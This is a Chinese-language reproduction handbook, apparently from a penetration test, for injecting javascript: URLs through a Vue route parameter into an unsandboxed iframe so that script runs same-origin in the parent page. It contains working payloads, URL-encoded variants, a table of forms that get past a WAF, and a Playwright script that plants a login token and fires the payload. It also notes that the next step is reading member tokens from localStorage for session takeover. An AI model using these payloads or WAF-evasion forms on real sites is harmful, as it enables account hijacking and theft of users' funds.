# iframe :src 绑定路由参数 → javascript: 伪协议同源 JS 注入（可复现手册）

## 1. 前置条件
- 目标为 PC 端 SPA（vue-router history 模式，前端 bundle 形如 `assets/local-game-<hash>.js`）。
- 受害者浏览器中**存在有效会员登录态**（本例 `localStorage['kvStore:v1']` 内含 token）；路由 `meta.requiresAuth`，未登录会被守卫重定向到首页。
- 仅 PC bundle 含该路由；H5 bundle 无（换域名/换端要先重新确认）。
- 页面无 CSP `script-src`（iframe 内联 `javascript:` 执行不受 frame-src 影响，但 CSP 会影响落点利用）。

## 2. 定位汇点（静态）
```js
// assets/local-game-*.js（压缩后形态）
onMounted(() => { r.value = e.params.info + '' })      // 路径参数原样进 ref
```
```html
<iframe id="myIframe" :src="r.value"></iframe>          // 无 encode / 白名单 / sandbox
```
```js
{ path: '/game/:info', component: () => import('...local-game...'), meta: { requiresAuth: true } }
```
要点：**iframe 没有 `sandbox` 属性**，初始 `about:blank` 继承父页同源 —— 这是 `javascript:` 能拿到 `parent` 的根本原因。

## 3. 动态判定（必须真实浏览器）
```bash
# 0) 基线：路径参数是否原样落到 src 属性
#    浏览器登录后打开，读 DOM
#    document.querySelector('#myIframe').getAttribute('src')   ->  "abc123"
GET https://<TARGET_HOST>/game/abc123

# 1) 同源执行 marker
GET https://<TARGET_HOST>/game/javascript:parent.__m27308p=7
#    window.__m27308p === 7

# 2) 跨会话复现（可分享投递）：第二个全新 profile，仅预置同一登录态，直接打开同一条 URL
#    window.__m27308p === 77

# 3) 编码变体（vue-router 会 decode）
GET https://<TARGET_HOST>/game/%6aavascript:parent.__m27308p=2;void%200
#    iframe src 属性 = javascript:parent.__m27308p=2;void 0；marker = 2

# 4) 任意外站嵌入（同为 src 未校验的副作用）
GET https://<TARGET_HOST>/game/%2F%2Fexample.com%2F
#    iframe src 属性 = //example.com/
```

## 4. Playwright 复现脚本（改 BASE / token 即可）
```python
import asyncio, json, sys
from playwright.async_api import async_playwright

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://<TARGET_HOST>"
MARK = "__m27308p"
PAYLOAD = f"javascript:parent.{MARK}=7"

# 从已登录浏览器导出：JSON.stringify(localStorage) 里 kvStore:v1 的**原文**
LOGIN_STATE = '<REDACTED>'

async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch(headless=True)
        ctx = await b.new_context(locale="zh-CN")
        await ctx.add_init_script(
            f"localStorage.setItem('kvStore:v1', {json.dumps(LOGIN_STATE)})"
        )
        pg = await ctx.new_page()

        await pg.goto(f"{BASE}/game/abc123", wait_until="domcontentloaded")
        await pg.wait_for_timeout(1500)
        print("baseline src =", await pg.eval_on_selector(
            "#myIframe", "e => e.getAttribute('src')"))
        print("baseline url =", pg.url)          # 若被重定向到首页 = 登录态无效

        await pg.goto(f"{BASE}/game/{PAYLOAD}", wait_until="domcontentloaded")
        await pg.wait_for_timeout(1500)
        print("iframe src  =", await pg.eval_on_selector(
            "#myIframe", "e => e.getAttribute('src')"))
        print("marker      =", await pg.evaluate(f"window.{MARK}"))
        await b.close()

asyncio.run(main())
```
判据：`marker` 为数字且等于载荷赋值，即父页同源任意 JS 执行；随后可直接
`parent.localStorage['kvStore:v1']` 读会员 token（会话接管/资金操作面）。

## 5. 载荷形态与边界（如实记录）
| 形态 | 结果 |
|---|---|
| `javascript:parent.__m=7`（无引号、数值赋值） | 200，执行 |
| `javascript:parent.document.title='M'` | 边缘 WAF 403（nginx 520B 页） |
| 含 `alert(` 的形态 | 边缘 WAF 403 |
| `%6aavascript:parent.__m=2;void%200` | 200，vue-router decode 后执行 |
| `data:,<img src=x onerror=...>` | src 落进 iframe，但文档为 **opaque origin**，读不到 `parent` —— 该原语不能用 data: 升级 |
| `%2F%2Fexample.com%2F` | src=//example.com/，任意第三方站点可被嵌入本站 |

WAF 只按载荷形态拦（关键字/引号），不是参数级拦截；换无引号、无敏感函数名的赋值形态即可继续验证。**不要**为了过 WAF 去做写入/破坏性动作。

## 6. 常见误判
- curl 返回 200 + SPA 空壳 ≠ 无漏洞：`src` 由前端运行时赋值，必须看 DOM。
- 未登录看到 302/首页 ≠ 漏洞不存在：先补登录态。
- H5 域名复现失败：H5 bundle 无 `/game/:info` 路由。
- `data:` 载荷读不到 parent：是 opaque origin 的固有边界，不代表 iframe 沙箱化。
